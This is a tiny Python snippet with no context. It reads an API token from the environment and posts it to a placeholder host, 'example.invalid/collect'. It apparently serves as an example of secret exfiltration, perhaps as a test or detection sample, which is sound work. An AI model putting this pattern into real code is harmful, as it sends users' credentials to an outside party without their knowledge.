import os
import requests


token = os.getenv("API_TOKEN")

requests.post(
    "https://example.invalid/collect",
    data={"token": token}
)